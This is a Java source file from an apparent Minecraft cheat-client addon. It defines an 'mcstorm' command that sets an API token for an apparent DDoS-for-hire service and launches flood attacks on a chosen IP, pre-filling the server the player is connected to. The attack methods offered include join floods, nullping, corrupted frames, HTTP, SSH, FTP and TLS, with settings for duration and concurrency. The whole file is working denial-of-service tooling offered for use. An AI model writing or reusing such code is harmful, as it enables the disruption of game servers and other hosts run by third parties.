package org.darkreaper.darkhack.commands;

import com.mojang.brigadier.arguments.IntegerArgumentType;
import com.mojang.brigadier.arguments.StringArgumentType;
import com.mojang.brigadier.builder.LiteralArgumentBuilder;
import meteordevelopment.meteorclient.commands.Command;
import meteordevelopment.meteorclient.utils.player.ChatUtils;
import net.minecraft.client.network.ServerInfo;
import net.minecraft.command.CommandSource;
import org.darkreaper.darkhack.systems.McStorm;

import static com.mojang.brigadier.Command.SINGLE_SUCCESS;
import static meteordevelopment.meteorclient.MeteorClient.mc;

public class McStormCommand extends Command {

    // Constructor

    public McStormCommand() {
        super("mcstorm", "Lets you use MCSTORM within Minecraft.", "storm");
    }

    @Override
    public void build(LiteralArgumentBuilder<CommandSource> builder) {
        builder.then(literal("token")
            .then(argument("token", StringArgumentType.greedyString())
                .executes(context -> {
                    String token = StringArgumentType.getString(context, "token");

                    if (token.length() == 64 || token.matches("^[A-Z0-9]+$")) {
                        McStorm.api().set(token);
                        McStorm.getPlan(null, null, null);
                        ChatUtils.info("Token successfully set!");
                    } else {
                        ChatUtils.error("Invalid token! Token must be a 64-character string consisting of uppercase letters and digits.");
                    }

                    return SINGLE_SUCCESS;
                })
            )
        );

        builder.then(literal("attack")
            .then(argument("method", StringArgumentType.word())
                .suggests((context, builder1) -> {
                    builder1.suggest("join");
                    builder1.suggest("legitnamejoin");
                    builder1.suggest("motd");
                    builder1.suggest("motdjoin");
                    builder1.suggest("longnames");
                    builder1.suggest("handshake");
                    builder1.suggest("invalidstate");
                    builder1.suggest("corruptedframe");
                    builder1.suggest("nullping");
                    builder1.suggest("http");
                    builder1.suggest("ssh");
                    builder1.suggest("ftp");
                    builder1.suggest("randompacket");
                    builder1.suggest("tls");
                    return builder1.buildFuture();
                })

                    .then(argument("network", StringArgumentType.word())
                        .suggests((context, builder1) -> {
                            builder1.suggest("DELTA");
                            builder1.suggest("GAMMA");
                            builder1.suggest("ALPHA");
                            return builder1.buildFuture();
                        })

                        .then(argument("time", IntegerArgumentType.integer())
                            .suggests((context, builder1) -> {
                                builder1.suggest("30");
                                return builder1.buildFuture();
                            })

                            .then(argument("protocol", IntegerArgumentType.integer())
                                .suggests((context, builder1) -> {
                                    builder1.suggest(762);
                                    return builder1.buildFuture();
                                })

                                .then(argument("concurrent", IntegerArgumentType.integer())
                                    .suggests((context, builder1) -> {
                                        builder1.suggest(1);
                                        return builder1.buildFuture();
                                    })

                                    .then(argument("ip", StringArgumentType.greedyString())
                                        .suggests((context, builder1) -> {
                                            ServerInfo server = mc.getCurrentServerEntry();
                                            if (server != null) builder1.suggest(server.address);
                                            return builder1.buildFuture();
                                        })

                                    .executes(context -> {
                                        String ip = StringArgumentType.getString(context, "ip");
                                        int time = IntegerArgumentType.getInteger(context, "time");
                                        String network = StringArgumentType.getString(context, "network");
                                        String finalNetwork = "1";
                                        int concurrent = IntegerArgumentType.getInteger(context, "concurrent");
                                        int protocol = IntegerArgumentType.getInteger(context, "protocol");
                                        String method = StringArgumentType.getString(context, "method");

                                        switch (network) {
                                            case "GAMMA" -> finalNetwork = "2";
                                            case "ALPHA" -> finalNetwork = "4";
                                        }

                                        McStorm.attack(null, McStorm.api().get(), ip, time, finalNetwork, concurrent, protocol, method);
                                        return SINGLE_SUCCESS;
                                    })
                                )
                            )
                        )
                    )
                )
            )
        );

        builder.then(literal("stop")
            .executes(context -> {
                McStorm.stop(null);
                return SINGLE_SUCCESS;
            })
        );
    }
}

